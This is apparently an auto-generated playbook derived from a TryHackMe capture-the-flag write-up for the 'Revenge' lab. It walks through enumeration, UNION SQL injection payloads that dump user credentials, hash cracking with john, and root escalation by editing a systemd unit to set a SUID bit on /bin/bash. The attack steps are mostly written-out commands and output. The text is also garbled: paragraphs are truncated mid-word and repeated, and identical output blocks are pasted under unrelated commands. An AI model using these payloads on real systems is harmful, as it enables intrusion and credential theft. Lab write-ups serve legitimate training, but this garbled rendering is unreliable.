# Revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-20E035339E5BE46F`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Revenge/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Revenge/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Billy Joel has sent you a message regarding your mission. Download it, read it and continue on.

## Concept

Billy Joel has sent you a message regarding your mission. Download it, read it and continue on.

## Objective

Reproduce the documented solution for Revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 1 - Message from Billy Joel
- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)

## Tools

gobuster, dirb, curl, python, file, john, dig

## Phases

### analysis: Task 1 - Message from Billy Joel

Billy Joel has sent you a message regarding your mission. Download it, read it and continue on.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# cat qTyAhRp.txt     
To whom it may concern,

I know it was you who hacked my blog.  I was really impressed with your skills.  You were a little sloppy 
and left a bit of a footprint so I was able to track you down.  But, thank you for taking me up on my offer.  
I've done some initial enumeration of the site because I know *some* things about hacking but not enough.  
For that reason, I'll let you do your own enumeration and checking.

What I want you to do is simple.  Break into the server that's running the website and deface the front page.  
I don't care how you do it, just do it.  But remember...DO NOT BRING DOWN THE SITE!  We don't want to cause irreparable damage.

When you finish the job, you'll get the rest of your payment.  We agreed upon $5,000.  
Half up-front and half when you finish.

Good luck,

Billy

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | nginx 1.14.0 (Ubuntu)

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# export RHOSTS={target_ip}
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 7253b77aebab22701cf73c7ac776d989 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDBiHOfDlVoYCp0+/LM7BhujeUicHQ+HwAidwcp1yMZE3j6K/7RW3XsNSEyUR8RpVaXAHl7ThNfD2pmzGPBV9uOjNlgNuzhASOgQuz9G4hQyLh5u1Sv9QR8R9udClyRoqUwGBfdNKjqAK2Kw7OghAHXlwUxniYRLUeAD60oLjm4uIv+1QlA2t5/LL6utV2ePWOEHe8WehXPGrstJtJ8Jf/uM48s0jhLhMEewzSqR2w0LWAGDFzOdfnOvcyQtJ9FeswJRG7fWXXsOms0Fp4lhTL4fknL+PSdWEPagTjRfUIRxskkFsaxI//3EulETC+gSa+KilVRfiKAGTdrdz7RL5sl
|   256 437700fbda42025852127dcd4e524fc3 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZ

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Products page: Contact page: Login page: Let's enumerate hidden directories and files via gobuster: Found hidden directory and file: /admin, /requirements.txt Let's take a look at the login page: Try to login? When I clicked the Login button, it'll send a GET request to /login with parameter action, which sounds useless... How about the /admin page that we found in gobuster? Same. Looks like login pages ar

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# echo "$RHOSTS revenge.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# gobuster dir -u http://revenge.thm/ -w /usr/share/wordlists/dirb/big.txt -t 40 -x txt,bak
[...]
/admin                (Status: 200) [Size: 4983]
/contact              (Status: 200) [Size: 6906]
/index                (Status: 200) [Size: 8541]
/login                (Status: 200) [Size: 4980]
/products             (Status: 200) [Size: 7254]
/requirements.txt     (Status: 200) [Size: 258]
/static               (Status: 301) [Size: 194] [--> http://revenge.thm/static/]

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Products page: Contact page: Login page: Let's enumerate hidden directories and files via gobuster: Found hidden directory and file: /admin, /requirements.txt Let's take a look at the login page: Try to login? When I clicked the Login button, it'll send a GET request to /login with parameter action, which sounds useless... How about the /admin page that we found in gobuster? Same. Looks like login pages ar

Documented artifact:

    
        Enter your login information
        

            
            Username
        
        
            
            Password
        
    
    Login
        send

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# gobuster dir -u http://revenge.thm/ -w /usr/share/wordlists/dirb/big.txt -t 40 -x txt,bak
[...]
/admin                (Status: 200) [Size: 4983]
/contact              (Status: 200) [Size: 6906]
/index                (Status: 200) [Size: 8541]
/login                (Status: 200) [Size: 4980]
/products             (Status: 200) [Size: 7254]
/requirements.txt     (Status: 200) [Size: 258]
/static               (Status: 301) [Size: 194] [--> http://revenge.thm/static/]

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Products page: Contact page: Login page: Let's enumerate hidden directories and files via gobuster: Found hidden directory and file: /admin, /requirements.txt Let's take a look at the login page: Try to login? When I clicked the Login button, it'll send a GET request to /login with parameter action, which sounds useless... How about the /admin page that we found in gobuster? Same. Looks like login pages ar

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# curl http://revenge.thm/requirements.txt   
attrs==19.3.0
bcrypt==3.1.7
cffi==1.14.1
click==7.1.2
Flask==1.1.2
Flask-Bcrypt==0.7.1
Flask-SQLAlchemy==2.4.4
itsdangerous==1.1.0
Jinja2==2.11.2
MarkupSafe==1.1.1
pycparser==2.20
PyMySQL==0.10.0
six==1.15.0
SQLAlchemy==1.3.18
Werkzeug==1.0.1

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# gobuster dir -u http://revenge.thm/ -w /usr/share/wordlists/dirb/big.txt -t 40 -x txt,bak
[...]
/admin                (Status: 200) [Size: 4983]
/contact              (Status: 200) [Size: 6906]
/index                (Status: 200) [Size: 8541]
/login                (Status: 200) [Size: 4980]
/products             (Status: 200) [Size: 7254]
/requirements.txt     (Status: 200) [Size: 258]
/static               (Status: 301) [Size: 194] [--> http://revenge.thm/static/]

### exploitation: Initial Foothold

Armed with above information, it looks like the products page is using SQL query to fetch product details. For example, if we want to view product 1, the SQL query will be: Let's test for SQL injection: This will always be evaluated as True, because 1 is equal to 1. No error. What if it evaluates as False? This will always be evaluated as False, because 1 is NOT equal to 0. We triggered an error. Hmm... Looks like it's vulnerable to SQL injection. But which type of SQL injection? Blind-Based? UN

Documented artifact:
SELECT * FROM product WHERE productId = 1;

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# python3 enum_database.py
id
username
_password
email
[-] Payload failed: 0 UNION ALL SELECT NULL,NULL,NULL,NULL,1,1,NULL,column_name FROM information_schema.columns WHERE table_name='system_user' LIMIT 1 OFFSET 4-- -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# python3 enum_database.py
1:server-admin:$2a$08${Redacted}:sadmin@duckyinc.org
2:kmotley:$2a$12${Redacted}:kmotley@duckyinc.org
3:dhughes:$2a$12${Redacted}:dhughes@duckyinc.org
[-] Payload failed: 0 UNION ALL SELECT NULL,NULL,NULL,NULL,1,1,NULL,CONCAT(id,':',username,':',_password,':',email) FROM system_user LIMIT 1 OFFSET 3-- -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt server-admin.txt            
[...]
{Redacted}         (server-admin)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# ssh server-admin@$RHOSTS
[...]
server-admin@{target_ip}'s password:
<REDACTED_SECRET>
################################################################################
#			 Ducky Inc. Web Server 00080012			       #
#	     This server is for authorized Ducky Inc. employees only	       #
#		   All actiions are being monitored and recorded

### exploitation: Initial Foothold (command 2)

Armed with above information, it looks like the products page is using SQL query to fetch product details. For example, if we want to view product 1, the SQL query will be: Let's test for SQL injection: This will always be evaluated as True, because 1 is equal to 1. No error. What if it evaluates as False? This will always be evaluated as False, because 1 is NOT equal to 0. We triggered an error. Hmm... Looks like it's vulnerable to SQL injection. But which type of SQL injection? Blind-Based? UN

Documented artifact:
1 AND 1-- -

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# python3 enum_database.py
id
username
_password
email
[-] Payload failed: 0 UNION ALL SELECT NULL,NULL,NULL,NULL,1,1,NULL,column_name FROM information_schema.columns WHERE table_name='system_user' LIMIT 1 OFFSET 4-- -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# python3 enum_database.py
1:server-admin:$2a$08${Redacted}:sadmin@duckyinc.org
2:kmotley:$2a$12${Redacted}:kmotley@duckyinc.org
3:dhughes:$2a$12${Redacted}:dhughes@duckyinc.org
[-] Payload failed: 0 UNION ALL SELECT NULL,NULL,NULL,NULL,1,1,NULL,CONCAT(id,':',username,':',_password,':',email) FROM system_user LIMIT 1 OFFSET 3-- -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt server-admin.txt            
[...]
{Redacted}         (server-admin)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# ssh server-admin@$RHOSTS
[...]
server-admin@{target_ip}'s password:
<REDACTED_SECRET>
################################################################################
#			 Ducky Inc. Web Server 00080012			       #
#	     This server is for authorized Ducky Inc. employees only	       #
#		   All actiions are being monitored and recorded

### exploitation: Initial Foothold (command 3)

Armed with above information, it looks like the products page is using SQL query to fetch product details. For example, if we want to view product 1, the SQL query will be: Let's test for SQL injection: This will always be evaluated as True, because 1 is equal to 1. No error. What if it evaluates as False? This will always be evaluated as False, because 1 is NOT equal to 0. We triggered an error. Hmm... Looks like it's vulnerable to SQL injection. But which type of SQL injection? Blind-Based? UN

Documented artifact:
1 AND 0-- -

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# python3 enum_database.py
id
username
_password
email
[-] Payload failed: 0 UNION ALL SELECT NULL,NULL,NULL,NULL,1,1,NULL,column_name FROM information_schema.columns WHERE table_name='system_user' LIMIT 1 OFFSET 4-- -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# python3 enum_database.py
1:server-admin:$2a$08${Redacted}:sadmin@duckyinc.org
2:kmotley:$2a$12${Redacted}:kmotley@duckyinc.org
3:dhughes:$2a$12${Redacted}:dhughes@duckyinc.org
[-] Payload failed: 0 UNION ALL SELECT NULL,NULL,NULL,NULL,1,1,NULL,CONCAT(id,':',username,':',_password,':',email) FROM system_user LIMIT 1 OFFSET 3-- -
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt server-admin.txt            
[...]
{Redacted}         (server-admin)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Revenge]
└─# ssh server-admin@$RHOSTS
[...]
server-admin@{target_ip}'s password:
<REDACTED_SECRET>
################################################################################
#			 Ducky Inc. Web Server 00080012			       #
#	     This server is for authorized Ducky Inc. employees only	       #
#		   All actiions are being monitored and recorded

### analysis: server-admin to root

Let's do some enumerations! Sudo permission: Looks like we can run /bin/systemctl on some services as root? I also found something weird in /opt: Bashfuscator. Hmm... Let's dig deeper into the sudo permission! We can run the following command as root: The sudoedit, and /bin/systemctl restart duckyinc.service looks interesting. Let's try to edit the duckyinc.service config file: Hmm... How about I set the User and Group to root, and add a SUID sticky bit to /bin/bash? Then restart the service: Ni

```bash
/bin/systemctl start duckyinc.service
/bin/systemctl enable duckyinc.service
/bin/systemctl restart duckyinc.service
/bin/systemctl daemon-reload
sudoedit /etc/systemd/system/duckyinc.service
```

**Expected:** server-admin@duckyinc:~$ sudo -l
[sudo] password for server-admin: 
Matching Defaults entries for server-admin on duckyinc:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User server-admin may run the following commands on duckyinc:
    (root) /bin/systemctl start duckyinc.service, /bin/systemctl enable duckyinc.service, /bin/systemctl
        restart duckyinc.service, /bin/systemctl daemon-reload, sudoedit
        /etc/systemd/system/duckyinc.service
...
server-admin@duckyinc:~$ ls -lah /opt
total 36K
drwxr-xr-x  3 root root 4.0K Aug 20  2020 .
drwxr-xr-x 24 root root 4.0K Aug  9  2020 ..
drwxr-xr-x 11 root root 4.0K Aug 12  2020 Bashfuscator
-rw-r--r--  1 root root  21K Aug 20  2020 mangled.sh
...
server-admin@duckyinc:~$ sudoedit /etc/systemd/system/duckyinc.service
...
[Unit]
Description=Gunicorn instance to serve DuckyInc Webapp
After=network.target

[Service]
User=flask-app
Group=www-data
WorkingDirectory=/var/www/duckyinc
ExecStart=/usr/local/bin/gunicorn --workers 3 --bind=unix:/var/www/duckyinc/duckyinc.sock --timeout 60 -m $
ExecReload=/bin/kill -s HUP $MAINPID                      
ExecStop=/bin/

### analysis: server-admin to root (command 2)

Let's do some enumerations! Sudo permission: Looks like we can run /bin/systemctl on some services as root? I also found something weird in /opt: Bashfuscator. Hmm... Let's dig deeper into the sudo permission! We can run the following command as root: The sudoedit, and /bin/systemctl restart duckyinc.service looks interesting. Let's try to edit the duckyinc.service config file: Hmm... How about I set the User and Group to root, and add a SUID sticky bit to /bin/bash? Then restart the service: Ni

Documented artifact:
server-admin@duckyinc:~$ sudo /bin/systemctl daemon-reload
server-admin@duckyinc:~$ sudo /bin/systemctl enable duckyinc.service
server-admin@duckyinc:~$ sudo /bin/systemctl start duckyinc.service
server-admin@duckyinc:~$ sudo /bin/systemctl restart duckyinc.service

server-admin@duckyinc:~$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.1M Jun  6  2019 /bin/bash

**Expected:** server-admin@duckyinc:~$ sudo -l
[sudo] password for server-admin: 
Matching Defaults entries for server-admin on duckyinc:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User server-admin may run the following commands on duckyinc:
    (root) /bin/systemctl start duckyinc.service, /bin/systemctl enable duckyinc.service, /bin/systemctl
        restart duckyinc.service, /bin/systemctl daemon-reload, sudoedit
        /etc/systemd/system/duckyinc.service
...
server-admin@duckyinc:~$ ls -lah /opt
total 36K
drwxr-xr-x  3 root root 4.0K Aug 20  2020 .
drwxr-xr-x 24 root root 4.0K Aug  9  2020 ..
drwxr-xr-x 11 root root 4.0K Aug 12  2020 Bashfuscator
-rw-r--r--  1 root root  21K Aug 20  2020 mangled.sh
...
server-admin@duckyinc:~$ sudoedit /etc/systemd/system/duckyinc.service
...
[Unit]
Description=Gunicorn instance to serve DuckyInc Webapp
After=network.target

[Service]
User=flask-app
Group=www-data
WorkingDirectory=/var/www/duckyinc
ExecStart=/usr/local/bin/gunicorn --workers 3 --bind=unix:/var/www/duckyinc/duckyinc.sock --timeout 60 -m $
ExecReload=/bin/kill -s HUP $MAINPID                      
ExecStop=/bin/

### analysis: Rooted

flag3.txt:

Documented artifact:
bash-4.4# cat /root/flag3.txt
<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Revenge/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Revenge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
